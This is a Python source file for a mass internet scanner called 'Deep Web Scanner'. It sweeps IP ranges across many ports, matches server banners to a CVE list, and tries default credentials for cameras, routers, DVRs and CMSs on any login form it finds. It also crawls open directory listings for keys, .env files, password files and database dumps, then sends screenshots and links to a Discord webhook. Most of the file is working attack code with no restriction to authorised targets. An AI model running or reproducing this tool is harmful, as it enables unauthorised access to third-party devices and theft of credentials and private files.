import asyncio
import ipaddress
import socket
import time
from datetime import datetime
from typing import Optional, List, Dict, Any
import requests
from bs4 import BeautifulSoup
from concurrent.futures import ThreadPoolExecutor
import re
from urllib.parse import urljoin, urlparse
import json
from pathlib import Path
import base64
import os
import random

requests.packages.urllib3.disable_warnings()

DISCORD_WEBHOOK_URL = os.getenv('DISCORD_WEBHOOK_URL', '')

# Known critical vulnerabilities for web servers
CRITICAL_VULNS = {
    'apache': [
        {'version_range': ['2.4.49', '2.4.50'], 'cve': 'CVE-2021-41773', 'severity': 'CRITICAL', 'description': 'Path traversal and RCE'},
        {'version_range': ['2.4.0', '2.4.48'], 'cve': 'CVE-2021-40438', 'severity': 'CRITICAL', 'description': 'SSRF vulnerability'},
        {'version_range': ['2.4.17', '2.4.38'], 'cve': 'CVE-2019-0211', 'severity': 'CRITICAL', 'description': 'Local privilege escalation'},
        {'version_range': ['2.2.0', '2.2.34'], 'cve': 'CVE-2017-15710', 'severity': 'HIGH', 'description': 'Out of bounds write'},
        {'version_range': ['2.4.0', '2.4.29'], 'cve': 'CVE-2017-9788', 'severity': 'HIGH', 'description': 'Uninitialized memory reflection'},
    ],
    'nginx': [
        {'version_range': ['0.6.18', '1.20.0'], 'cve': 'CVE-2021-23017', 'severity': 'HIGH', 'description': 'Off-by-one in resolver'},
        {'version_range': ['0.5.6', '1.13.2'], 'cve': 'CVE-2017-7529', 'severity': 'HIGH', 'description': 'Integer overflow (Range filter)'},
        {'version_range': ['1.3.9', '1.4.0'], 'cve': 'CVE-2013-4547', 'severity': 'HIGH', 'description': 'Request smuggling'},
        {'version_range': ['0.1.0', '1.5.11'], 'cve': 'CVE-2014-0133', 'severity': 'HIGH', 'description': 'SPDY heap buffer overflow'},
    ],
    'iis': [
        {'version': '7.5', 'cve': 'CVE-2015-1635', 'severity': 'CRITICAL', 'description': 'HTTP.sys RCE (MS15-034)'},
        {'version': '10.0', 'cve': 'CVE-2022-21907', 'severity': 'CRITICAL', 'description': 'HTTP Protocol Stack RCE'},
        {'version': '8.5', 'cve': 'CVE-2017-7269', 'severity': 'CRITICAL', 'description': 'WebDAV ScStoragePathFromUrl buffer overflow'},
    ],
    'lighttpd': [
        {'version_range': ['1.4.0', '1.4.54'], 'cve': 'CVE-2018-19052', 'severity': 'HIGH', 'description': 'Path traversal'},
    ],
    'tomcat': [
        {'version_range': ['8.5.0', '8.5.50'], 'cve': 'CVE-2020-1938', 'severity': 'CRITICAL', 'description': 'AJP Request Injection (Ghostcat)'},
        {'version_range': ['7.0.0', '7.0.99'], 'cve': 'CVE-2020-1938', 'severity': 'CRITICAL', 'description': 'AJP Request Injection (Ghostcat)'},
        {'version_range': ['9.0.0', '9.0.30'], 'cve': 'CVE-2020-1938', 'severity': 'CRITICAL', 'description': 'AJP Request Injection (Ghostcat)'},
    ]
}

INTERESTING_PATTERNS = {
    'config': ['.env', 'config.php', 'config.json', 'settings.php', 'database.yml',
               'wp-config.php', '.htpasswd', 'web.config', 'app.config'],
    'credentials': ['password', 'credentials', 'auth', 'users.txt', 'passwd',
                    'shadow', 'htpasswd', 'user.txt'],
    'upload': ['upload.php', 'uploader.php', 'fileupload', 'upload_file.php',
               'file_upload.php', 'uploadfile.php'],
    'backup': ['.sql', '.zip', '.tar.gz', '.bak', 'backup', 'dump.sql',
               '.tar', '.rar', 'database.sql'],
    'sensitive': ['id_rsa', '.pem', '.key', 'private', 'secret', 'privatekey',
                  '.pfx', '.p12']
}

# Common default credentials for various systems
DEFAULT_CREDENTIALS = [
    # Generic defaults
    {'username': 'admin', 'password': 'admin', 'description': 'Generic admin'},
    {'username': 'admin', 'password': 'password', 'description': 'Generic admin'},
    {'username': 'admin', 'password': '1234', 'description': 'Generic admin'},
    {'username': 'admin', 'password': '12345', 'description': 'Generic admin'},
    {'username': 'admin', 'password': '', 'description': 'Generic admin (no password)'},
    {'username': 'administrator', 'password': 'administrator', 'description': 'Generic administrator'},
    {'username': 'root', 'password': 'root', 'description': 'Generic root'},
    {'username': 'root', 'password': 'admin', 'description': 'Generic root'},
    {'username': 'user', 'password': 'user', 'description': 'Generic user'},

    # IP Cameras
    {'username': 'admin', 'password': '888888', 'description': 'IP Camera'},
    {'username': 'admin', 'password': '123456', 'description': 'IP Camera'},
    {'username': 'admin', 'password': '4321', 'description': 'IP Camera'},
    {'username': 'admin', 'password': '1111', 'description': 'IP Camera'},
    {'username': 'admin', 'password': '00000000', 'description': 'Hikvision'},
    {'username': 'admin', 'password': '12345', 'description': 'Dahua/Hikvision'},
    {'username': 'admin', 'password': 'admin123', 'description': 'Foscam'},
    {'username': 'admin', 'password': '', 'description': 'Foscam (no password)'},
    {'username': 'root', 'password': 'pass', 'description': 'IP Camera'},
    {'username': 'root', 'password': '12345', 'description': 'IP Camera'},
    {'username': 'supervisor', 'password': 'supervisor', 'description': 'IP Camera'},
    {'username': 'ubnt', 'password': 'ubnt', 'description': 'Ubiquiti'},

    # Routers and Network Devices
    {'username': 'admin', 'password': 'admin', 'description': 'Router'},
    {'username': 'admin', 'password': 'password', 'description': 'Router'},
    {'username': 'admin', 'password': '1234', 'description': 'TP-Link'},
    {'username': 'admin', 'password': '', 'description': 'D-Link (no password)'},
    {'username': 'root', 'password': 'root', 'description': 'Router'},
    {'username': 'admin', 'password': 'smcadmin', 'description': 'SMC Router'},

    # CMS and Web Applications
    {'username': 'admin', 'password': 'admin', 'description': 'WordPress/Joomla'},
    {'username': 'admin', 'password': 'admin123', 'description': 'Generic CMS'},
    {'username': 'administrator', 'password': 'administrator', 'description': 'Generic CMS'},
    {'username': 'admin', 'password': 'changeme', 'description': 'Default changeme'},

    # Database defaults
    {'username': 'root', 'password': '', 'description': 'MySQL (no password)'},
    {'username': 'root', 'password': 'root', 'description': 'MySQL'},
    {'username': 'admin', 'password': 'admin', 'description': 'phpMyAdmin'},
    {'username': 'sa', 'password': '', 'description': 'MSSQL (no password)'},

    # DVR/NVR Systems
    {'username': 'admin', 'password': '1234', 'description': 'DVR/NVR'},
    {'username': 'admin', 'password': '12345', 'description': 'DVR/NVR'},
    {'username': 'admin', 'password': '123456', 'description': 'DVR/NVR'},
    {'username': 'admin', 'password': 'admin', 'description': 'DVR/NVR'},
    {'username': '666666', 'password': '666666', 'description': 'DVR'},
    {'username': '888888', 'password': '888888', 'description': 'DVR'},

    # IoT Devices
    {'username': 'admin', 'password': 'admin', 'description': 'IoT Device'},
    {'username': 'pi', 'password': 'raspberry', 'description': 'Raspberry Pi'},
    {'username': 'root', 'password': 'toor', 'description': 'IoT Device'},
]

def parse_version(version_str: str) -> Optional[tuple]:
    """Parse version string into tuple for comparison"""
    try:
        match = re.search(r'(\d+\.[\d.]+)', version_str)
        if match:
            version = match.group(1)
            return tuple(map(int, version.split('.')))
        return None
    except:
        return None

def check_vulnerabilities(server_header: str) -> List[Dict[str, str]]:
    """Check server version against known vulnerabilities"""
    if not server_header:
        return []

    server_lower = server_header.lower()
    vulnerabilities = []

    server_type = None
    if 'apache' in server_lower:
        server_type = 'apache'
    elif 'nginx' in server_lower:
        server_type = 'nginx'
    elif 'iis' in server_lower or 'microsoft' in server_lower:
        server_type = 'iis'
    elif 'lighttpd' in server_lower:
        server_type = 'lighttpd'
    elif 'tomcat' in server_lower:
        server_type = 'tomcat'

    if not server_type or server_type not in CRITICAL_VULNS:
        return []

    server_version = parse_version(server_header)
    if not server_version:
        return []

    for vuln in CRITICAL_VULNS[server_type]:
        vulnerable = False

        if 'version_range' in vuln:
            min_ver = parse_version(vuln['version_range'][0])
            max_ver = parse_version(vuln['version_range'][1])
            if min_ver and max_ver and min_ver <= server_version <= max_ver:
                vulnerable = True

        elif 'version' in vuln:
            exact_ver = parse_version(vuln['version'])
            if exact_ver and server_version == exact_ver:
                vulnerable = True

        if vulnerable:
            vulnerabilities.append({
                'cve': vuln['cve'],
                'severity': vuln['severity'],
                'description': vuln['description'],
                'server': server_header
            })

    return vulnerabilities

def test_default_credentials(url: str, soup: BeautifulSoup) -> Optional[Dict[str, Any]]:
    """Test default credentials on login forms"""
    try:
        # Find login form
        forms = soup.find_all('form')
        login_form = None

        for form in forms:
            # Check if form has password field
            password_fields = form.find_all('input', {'type': 'password'})
            if password_fields:
                login_form = form
                break

        if not login_form:
            return None

        # Extract form action and method
        form_action = login_form.get('action', '')
        form_method = login_form.get('method', 'post').lower()
        target_url = urljoin(url, form_action) if form_action else url

        # Find username and password field names
        username_field = None
        password_field = None

        # Common username field names
        for name in ['username', 'user', 'login', 'email', 'id', 'name', 'usr']:
            field = login_form.find('input', {'name': re.compile(name, re.I)})
            if field and field.get('type', 'text').lower() != 'password':
                username_field = field.get('name')
                break

        # Password field
        pwd_field = login_form.find('input', {'type': 'password'})
        if pwd_field:
            password_field = pwd_field.get('name')

        if not username_field or not password_field:
            return None

        # Test a few common credentials (limit to prevent lockouts)
        session = requests.Session()
        session.headers['User-Agent'] = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'

        # Test only the first 5 most common credentials to avoid lockouts
        for cred in DEFAULT_CREDENTIALS[:5]:
            try:
                data = {
                    username_field: cred['username'],
                    password_field: cred['password']
                }

                # Add any hidden fields
                hidden_fields = login_form.find_all('input', {'type': 'hidden'})
                for field in hidden_fields:
                    field_name = field.get('name')
                    field_value = field.get('value', '')
                    if field_name:
                        data[field_name] = field_value

                if form_method == 'get':
                    response = session.get(target_url, params=data, timeout=10, verify=False, allow_redirects=False)
                else:
                    response = session.post(target_url, data=data, timeout=10, verify=False, allow_redirects=False)

                # Check for successful login indicators
                # 1. HTTP redirect (302, 301)
                if response.status_code in [301, 302, 303, 307, 308]:
                    redirect_location = response.headers.get('Location', '')
                    # Check if redirect is not back to login page
                    if not any(x in redirect_location.lower() for x in ['login', 'signin', 'auth', 'error']):
                        return {
                            'credentials_found': True,
                            'username': cred['username'],
                            'password': cred['password'],
                            'credential_type': cred['description'],
                            'login_url': target_url,
                            'redirect_location': redirect_location
                        }

                # 2. Success in response content
                success_indicators = ['dashboard', 'welcome', 'logout', 'successful', 'success']
                fail_indicators = ['invalid', 'incorrect', 'failed', 'error', 'wrong']

                response_text_lower = response.text.lower()
                has_success = any(indicator in response_text_lower for indicator in success_indicators)
                has_fail = any(indicator in response_text_lower for indicator in fail_indicators)

                if has_success and not has_fail:
                    return {
                        'credentials_found': True,
                        'username': cred['username'],
                        'password': cred['password'],
                        'credential_type': cred['description'],
                        'login_url': target_url,
                        'redirect_location': None
                    }

                # Small delay to avoid triggering rate limits
                time.sleep(0.5)

            except Exception as e:
                continue

        return None

    except Exception as e:
        return None

class DirectoryCrawler:
    def __init__(self, base_url: str, max_depth: int = 3):
        self.base_url = base_url
        self.max_depth = max_depth
        self.visited = set()
        self.findings = []
        self.session = requests.Session()
        self.session.headers['User-Agent'] = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        self.session.verify = False
        
    def is_directory_listing(self, response: requests.Response, soup: BeautifulSoup) -> bool:
        text_lower = response.text.lower()
        title = soup.find('title')
        title_text = title.get_text().lower() if title else ''
        
        indicators = [
            'index of /' in text_lower,
            'directory listing' in text_lower,
            'parent directory' in text_lower,
            title_text.startswith('index of')
        ]
        return any(indicators)
    
    def extract_files_from_listing(self, soup: BeautifulSoup, current_url: str) -> List[Dict[str, str]]:
        files = []
        
        for link in soup.find_all('a'):
            href = link.get('href', '')
            if not href or href.startswith('?') or href == '../':
                continue
                
            filename = link.get_text().strip()
            full_url = urljoin(current_url, href)
            
            size = None
            parent = link.parent
            if parent:
                text = parent.get_text()
                size_match = re.search(r'(\d+\.?\d*[KMG]?)', text)
                if size_match:
                    size = size_match.group(1)
            
            files.append({
                'name': filename,
                'url': full_url,
                'size': size,
                'is_directory': href.endswith('/')
            })
        
        return files
    
    def check_interesting_file(self, filename: str) -> Optional[str]:
        filename_lower = filename.lower()
        
        for category, patterns in INTERESTING_PATTERNS.items():
            for pattern in patterns:
                if pattern in filename_lower:
                    return category
        return None
    
    def crawl_directory(self, url: str, depth: int = 0) -> List[Dict[str, Any]]:
        if depth > self.max_depth or url in self.visited:
            return []
        
        self.visited.add(url)
        local_findings = []
        
        try:
            response = self.session.get(url, timeout=15, verify=False)
            soup = BeautifulSoup(response.text, 'html.parser')
            
            if not self.is_directory_listing(response, soup):
                return []
            
            files = self.extract_files_from_listing(soup, url)
            
            for file_info in files:
                category = self.check_interesting_file(file_info['name'])
                
                if category:
                    finding = {
                        'url': file_info['url'],
                        'filename': file_info['name'],
                        'category': category,
                        'size': file_info['size'],
                        'parent_directory': url
                    }
                    local_findings.append(finding)
                    self.findings.append(finding)
                
                if file_info['is_directory'] and depth < self.max_depth:
                    sub_findings = self.crawl_directory(file_info['url'], depth + 1)
                    local_findings.extend(sub_findings)
            
        except Exception as e:
            print(f"[ERROR] Crawling {url}: {e}")
        
        return local_findings

def take_screenshot(url: str) -> Optional[str]:
    try:
        from playwright.sync_api import sync_playwright
        
        with sync_playwright() as p:
            browser = p.chromium.launch(
                headless=True, 
                args=['--no-sandbox', '--disable-dev-shm-usage', '--ignore-certificate-errors']
            )
            context = browser.new_context(ignore_https_errors=True)
            page = context.new_page(viewport={'width': 1280, 'height': 720})
            
            try:
                page.goto(url, timeout=30000, wait_until='domcontentloaded')
                screenshot_bytes = page.screenshot(full_page=True)
            except Exception as e:
                print(f"[ERROR] Screenshot navigation failed for {url}: {e}")
                browser.close()
                return None
            
            browser.close()
            
            timestamp = int(time.time())
            filename = f"screenshots/{timestamp}_{urlparse(url).netloc.replace(':', '_')}.png"
            Path("screenshots").mkdir(exist_ok=True)
            with open(filename, 'wb') as f:
                f.write(screenshot_bytes)
            
            print(f"[SCREENSHOT] Saved: {filename}")
            return base64.b64encode(screenshot_bytes).decode('utf-8')
    except Exception as e:
        print(f"[ERROR] Screenshot failed for {url}: {e}")
        return None

def send_discord_notification(findings: List[Dict[str, Any]], url: str, vulnerabilities: List[Dict[str, str]] = None):
    if not DISCORD_WEBHOOK_URL:
        print("[INFO] Discord webhook not configured")
        return
    
    embed = {
        "title": "ALERT: Open Directory with Sensitive Files Found!",
        "description": f"**URL:** {url}\n**Files Found:** {len(findings)}",
        "color": 16711680,
        "timestamp": datetime.utcnow().isoformat(),
        "fields": []
    }
    
    if vulnerabilities:
        vuln_text = "\n".join([f"**[{v['severity']}]** {v['cve']}: {v['description']}" for v in vulnerabilities])
        embed["fields"].append({
            "name": "VULNERABILITIES DETECTED",
            "value": vuln_text,
            "inline": False
        })
    
    by_category = {}
    for finding in findings[:20]:
        cat = finding['category']
        if cat not in by_category:
            by_category[cat] = []
        by_category[cat].append(finding)
    
    for category, items in by_category.items():
        field_value = "\n".join([f"* [{f['filename']}]({f['url']})" for f in items[:5]])
        if len(items) > 5:
            field_value += f"\n... and {len(items) - 5} more"
        
        embed["fields"].append({
            "name": f">> {category.upper()} ({len(items)})",
            "value": field_value,
            "inline": False
        })
    
    payload = {"username": "Deep Web Scanner", "embeds": [embed]}
    
    try:
        response = requests.post(DISCORD_WEBHOOK_URL, json=payload)
        response.raise_for_status()
        print(f"[DISCORD] Notification sent for {url}")
    except Exception as e:
        print(f"[ERROR] Discord notification failed: {e}")

class DeepWebScanner:
    def __init__(self, ports=None, callback=None):
        self.results = []
        self.stats = {
            'total_scanned': 0,
            'webservers_found': 0,
            'directory_listings': 0,
            'interesting_findings': 0,
            'current_ip_range': None,
            'current_ip': None
        }
        self.ports = ports or [80, 443, 3000, 3128, 5000, 8080, 8081, 8443, 4434]
        self.callback = callback
        self.running = False
        
    def check_port(self, ip: str, port: int) -> bool:
        try:
            with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
                sock.settimeout(1)
                result = sock.connect_ex((ip, port))
                return result == 0
        except:
            return False
    
    def check_website(self, ip: str, port: int) -> Optional[Dict[str, Any]]:
        try:
            protocol = 'https' if port in [443, 8443, 4434] else 'http'
            url = f"{protocol}://{ip}" if port in [80, 443] else f"{protocol}://{ip}:{port}"
            
            session = requests.Session()
            session.headers['User-Agent'] = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
            
            head = session.head(url, timeout=10, verify=False, allow_redirects=True)
            content_type = head.headers.get('content-type', '').lower()
            
            allowed_types = ['html', 'text', 'plain', 'xml']
            if not any(ct in content_type for ct in allowed_types):
                return None
            
            response = session.get(url, timeout=15, verify=False)
            
            if response.status_code in [400, 401, 403, 404, 500, 502, 503, 504]:
                return None
            
            soup = BeautifulSoup(response.text, 'html.parser')
            
            title = soup.find('title')
            title_text = title.get_text().strip() if title else 'No title'
            
            default_titles = [
                'apache2 ubuntu default page',
                'apache http server test page',
                'test page for the apache http server',
                'nginx default page',
                'welcome to nginx',
                'apache2 debian default page',
                'iis windows server',
                'it works!',
                'default web site page',
                'under construction',
                'coming soon',
                'default page'
            ]
            
            title_lower = title_text.lower()
            
            crawler = DirectoryCrawler(url)
            is_dir_listing = crawler.is_directory_listing(response, soup)
            
            is_default_page = any(default in title_lower for default in default_titles)
            if is_default_page and not is_dir_listing:
                return None
            
            text_lower = response.text.lower()
            default_content_indicators = [
                'it works!',
                'apache2 ubuntu default page',
                'this is the default web page for this server',
                'the web server is running but no content',
                'if you can see this page, the web server',
                'placeholder page'
            ]
            
            if len(response.content) < 2000:
                if any(indicator in text_lower for indicator in default_content_indicators):
                    return None
            
            server = response.headers.get('Server', 'Unknown')
            
            vulns = check_vulnerabilities(server)
            
            has_login = len(soup.find_all(attrs={'type': 'password'})) > 0

            result = {
                'url': url,
                'ip': ip,
                'port': port,
                'title': title_text,
                'server': server,
                'content_size': len(response.content),
                'has_login': has_login,
                'timestamp': datetime.now().isoformat(),
                'is_directory_listing': False,
                'status_code': response.status_code,
                'vulnerabilities': vulns
            }

            if vulns:
                print(f"[VULN] {url} - {server}")
                for v in vulns:
                    print(f"       [{v['severity']}] {v['cve']}: {v['description']}")

            # Test default credentials if login form is present
            if has_login:
                print(f"[LOGIN] Testing default credentials on {url}...")
                cred_result = test_default_credentials(url, soup)
                if cred_result:
                    result['default_credentials'] = cred_result
                    print(f"[CREDS FOUND] {url} - {cred_result['username']}:{cred_result['password']} ({cred_result['credential_type']})")
                    if cred_result.get('redirect_location'):
                        print(f"              Redirects to: {cred_result['redirect_location']}")
            
            if is_dir_listing:
                result['is_directory_listing'] = True
                print(f"[DIRECTORY] Found at {url}, crawling...")
                
                findings = crawler.crawl_directory(url)
                
                if findings:
                    result['findings'] = findings
                    result['findings_count'] = len(findings)
                    
                    print(f"[SCREENSHOT] Taking screenshot of {url}...")
                    screenshot = take_screenshot(url)
                    if screenshot:
                        result['screenshot'] = screenshot
                    
                    send_discord_notification(findings, url, vulns)
                    self.stats['interesting_findings'] += len(findings)
                
                self.stats['directory_listings'] += 1
            
            has_vulns = len(vulns) > 0
            has_login = result['has_login']
            is_interesting = has_vulns or has_login or is_dir_listing
            
            if not is_interesting:
                return None
            
            self.stats['webservers_found'] += 1
            return result
            
        except Exception as e:
            return None
    
    def scan_ip_range(self, ip_range: str, max_workers: int = 100):
        if not self.running:
            return

        print(f"[SCAN] Starting scan of {ip_range}")

        # Update current IP range being scanned
        self.stats['current_ip_range'] = ip_range
        if self.callback:
            self.callback({'type': 'stats', 'data': self.stats})

        if '-' in ip_range:
            start_ip, end_ip = ip_range.split('-')
            start = ipaddress.IPv4Address(start_ip.strip())
            end = ipaddress.IPv4Address(end_ip.strip())
            
            current = start
            ips_to_scan = []
            while current <= end:
                ips_to_scan.append(str(current))
                current += 1
        elif '/' in ip_range:
            network = ipaddress.ip_network(ip_range.strip())
            ips_to_scan = [str(ip) for ip in network.hosts()]
        else:
            ips_to_scan = [ip_range.strip()]
        
        total_checks = len(ips_to_scan) * len(self.ports)
        print(f"[INFO] Scanning {len(ips_to_scan)} IPs across {len(self.ports)} ports ({total_checks} total checks)")
        
        scan_targets = []
        for ip in ips_to_scan:
            for port in self.ports:
                scan_targets.append((ip, port))
        
        def scan_target(target):
            ip, port = target
            if not self.running:
                return None

            self.stats['total_scanned'] += 1
            self.stats['current_ip'] = ip

            # Send updates less frequently: first 100 checks, then every 100 checks
            if self.stats['total_scanned'] <= 100 or self.stats['total_scanned'] % 100 == 0:
                if self.callback:
                    self.callback({'type': 'stats', 'data': self.stats})
            
            if self.check_port(ip, port):
                result = self.check_website(ip, port)
                if result:
                    self.results.append(result)
                    print(f"[FOUND] {result['url']} - {result['title']}")
                    
                    if result.get('is_directory_listing'):
                        print(f"        Directory listing with {result.get('findings_count', 0)} interesting files")
                    
                    if self.callback:
                        self.callback({'type': 'result', 'data': result})
                    
                    return result
            return None
        
        with ThreadPoolExecutor(max_workers=max_workers) as executor:
            executor.map(scan_target, scan_targets)
        
        if self.callback:
            self.callback({'type': 'stats', 'data': self.stats})
        
        return self.stats
    
    def scan_from_file(self, input_file: str, max_workers: int = 100):
        print(f"[FILE] Reading IP ranges from {input_file}")

        try:
            with open(input_file, 'r') as f:
                lines = f.readlines()

            valid_lines = [l.strip() for l in lines if l.strip() and not l.strip().startswith('#')]

            # Randomize the order of IP ranges
            random.shuffle(valid_lines)
            print(f"[INFO] Found {len(valid_lines)} IP ranges to scan (randomized order)")

            for idx, line in enumerate(valid_lines, 1):
                if not self.running:
                    break
                print(f"\n[{idx}/{len(valid_lines)}] Processing range: {line}")
                self.scan_ip_range(line, max_workers)
            
            print(f"\n[COMPLETE] Scan finished!")
            print(f"  Total checked: {self.stats['total_scanned']}")
            print(f"  Webservers: {self.stats['webservers_found']}")
            print(f"  Open directories: {self.stats['directory_listings']}")
            print(f"  Sensitive files: {self.stats['interesting_findings']}")
            
            Path("results").mkdir(exist_ok=True)
            timestamp = int(time.time())
            result_file = f'results/scan_{timestamp}.json'
            with open(result_file, 'w') as f:
                json.dump({
                    'stats': self.stats,
                    'results': self.results,
                    'timestamp': datetime.now().isoformat()
                }, f, indent=2)
            
            print(f"\n[SAVED] Results saved to {result_file}")
            
        except FileNotFoundError:
            print(f"[ERROR] Input file not found: {input_file}")
        except Exception as e:
            print(f"[ERROR] Error reading file: {e}")
    
    def stop(self):
        self.running = False
        print("[STOP] Scan stopped")